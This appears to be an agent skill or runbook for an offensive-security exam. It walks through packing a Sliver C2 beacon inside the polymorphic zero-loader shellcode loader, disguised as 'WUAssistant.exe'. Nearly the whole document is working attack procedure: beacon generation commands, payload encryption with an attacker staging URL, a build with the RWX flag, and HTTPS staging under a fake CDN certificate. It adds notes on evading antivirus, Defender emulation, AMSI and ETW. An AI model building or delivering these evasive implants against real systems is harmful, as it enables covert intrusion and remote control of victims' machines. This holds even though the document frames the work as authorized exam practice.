---
name: payload-zero-loader
description: >-
  OSAI exam payload-packing skill: zero-loader polymorphic x64 shellcode
  loader packed around a Sliver beacon, built on the Windows dev VM (local LAN
  only) with artifacts staged from Kali (OSAI network). Covers the two-machine
  workflow, the mandatory RWX flag for Sliver, HTTPS staging, and stealth
  notes. Converted from reference/zero-loader-usage.md (canonical version now
  lives here).
---

# Payload packing - zero-loader + Sliver

Authorized OSAI exam use only. Work only against assigned targets.
Source: https://github.com/xAL6/zero-loader (README + build.bat + Encrypt.py
verified 2026-12-25). Tool locations (repo clone path, VS install): fill in
`collection/tools-locations.md` before the exam.

## 1. What it is (one paragraph)

Polymorphic x64 Windows shellcode loader (C + MASM, zero CRT). The EXE never
embeds the payload: at runtime it downloads an encrypted `payload.dat` over
HTTPS (self-signed certs OK - built-in bypass), decrypts in memory
(Chaskey-12 CTR), decompresses (LZNT1), and executes via module stomping into
a legitimate DLL's `.text` (fallbacks: ghostly/phantom hollowing, private
RW->RX last resort). Evasion per build: indirect syscalls from clean
`\KnownDlls\ntdll.dll`, patchless AMSI/ETW bypass (hardware breakpoints), call
stack spoofing, fiber execution (no new thread), anti-emulation prologue, and
full polymorphism - every Encrypt.py + build.bat run produces a unique binary.

## 2. Two machines, two Kali IPs

- **Kali** - on the OSAI network AND the local LAN:
  - `<KALI_OSAI_IP>` - OSAI/target network (usually `tun0`). The ONLY address
    baked into payloads (staging URL, C2 endpoint).
  - `<KALI_LOCAL_IP>` - local LAN shared with the Windows dev VM. scp transfers
    only - never appears in a payload.
- **Windows dev VM** - local LAN only, NEVER on the OSAI network. It only
  builds: pull `beac.bin` from Kali, run `Encrypt.py` + `build.bat`, push
  artifacts back. Requirements: Windows 10/11 x64, VS 2022+ (MSVC + ml64),
  Python 3.x, zero-loader repo cloned (path in tools-locations), scp available.

```
Kali: beac.bin --scp--> Windows: Encrypt.py + build.bat --scp--> Kali: payload.dat + WUAssistant.exe
(scp both ways uses <KALI_LOCAL_IP>; every address baked into a payload is <KALI_OSAI_IP>)
```

## 3. Workflow

### 3.1 Kali - listener + beacon shellcode

```
sliver > mtls
sliver > generate beacon --mtls <KALI_OSAI_IP>:8888 --os windows --arch amd64 --format shellcode --seconds 60 --jitter 30 --save . -N beac
```

Produces `beac.bin` in the sliver console's working directory.

### 3.2 Windows dev VM - pull beac.bin (over the LAN)

```
scp <KALI_USER>@<KALI_LOCAL_IP>:<SLIVER_CONSOLE_DIR>/beac.bin .     # run inside the zero-loader repo root
```

### 3.3 Windows dev VM - encrypt the shellcode

```
python Encrypt.py beac.bin --url https://<KALI_OSAI_IP>:8443/payload.dat
```

- The URL MUST use `<KALI_OSAI_IP>`, NOT `<KALI_LOCAL_IP>` - the target
  fetches it over the OSAI network. The Windows VM cannot reach that URL;
  that is expected, never "fix" it.
- Writes `payload.dat` + auto-generates `Payload.h` (never edit). Output
  filename defaults to the URL basename; `--out <FILE>` overrides.

### 3.4 Windows dev VM - build (RWX flag REQUIRED for Sliver)

Sliver implants are Go-based and need RWX pages. Run in **cmd.exe** (`set` does
not export the variable in PowerShell):

```cmd
set CFLAGS_EXTRA=/DRWX_SHELLCODE
build.bat                                   REM -> WUAssistant.exe
build.bat uac                               REM same, with requireAdministrator manifest
```

Re-run 3.3 + 3.4 for every delivery - each run is a brand-new binary
(polymorphism is the point).

### 3.5 Windows dev VM -> Kali - upload artifacts (over the LAN)

Kali first (once): `mkdir -p ~/stage`

Windows dev VM:

```
scp payload.dat WUAssistant.exe <KALI_USER>@<KALI_LOCAL_IP>:~/stage/
```

(Fallback if scp is unavailable on the VM: `python3 -m http.server 8000` on Kali
in the beac.bin directory, then download from Windows via browser/PowerShell.)

### 3.6 Kali - stage payload.dat over HTTPS

```
cd ~/stage
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 30 -nodes -subj "/CN=cdn-update.net"
openssl s_server -accept 8443 -key key.pem -cert cert.pem -WWW
```

The target fetches `https://<KALI_OSAI_IP>:8443/payload.dat`; the file must be
up BEFORE the target runs the EXE - no download, no execution. Self-test:
`curl -k https://<KALI_OSAI_IP>:8443/payload.dat -o /dev/null -w '%{http_code}\n'`
must return `200`.

### 3.7 Target - execute; beacon -> session

1. Deliver `WUAssistant.exe` (on Kali) to the target and run it.
2. `sliver > beacons` shows the first check-in (up to `--seconds 60` wait).
3. `use <BEACON_ID>` then `interactive` - full flow in `collection/c2-sliver.md`.

## Stealth notes

- Rebuild for every delivery (fresh keys/nonces/metadata each time); never
  reuse one packed binary across targets.
- Alternative packer source: your `for-osep` repo (path in
  `collection/tools-locations.md`) has C# AES shellcode runners under
  `aes-loaders/` - compile from source on Kali (`mcs`) with a fresh
  `encrypt-buf.ps1` key per build. Zero-loader above remains the canonical
  exam pipeline.
- Never run prebuilt payload buffers from any public repo raw on an exam
  target - they are signatured. Only freshly built/packed payloads.
- The loader bails inside Defender's emulator (anti-emulation prologue) -
  if a target silently does nothing, that is a possible cause, not a broken
  build; check staging reachability first (3.6 self-test).
- Optional variants exist (DLL sideloading via `SideloadGen.py` +
  `build.bat sideload`, local web console) - not needed for the minimal exam
  workflow; see the upstream README if a target demands them.

## Troubleshooting

- Loader runs but no beacon and no fetch in the s_server console: staging URL
  was baked with `<KALI_LOCAL_IP>` - rebuild from 3.3 with `<KALI_OSAI_IP>`.
- Staged and ran but no check-in: mtls endpoint wrong or listener down -
  verify `jobs` and `--mtls <KALI_OSAI_IP>:8888`.
- scp fails: transfers must use `<KALI_LOCAL_IP>` - the OSAI IP is not
  reachable from the LAN side.
- Suspect AV/emulation: rebuild with `DEBUG` (logs to `debug.log`, skips
  anti-analysis) or regenerate a fresh binary (3.3 + 3.4).
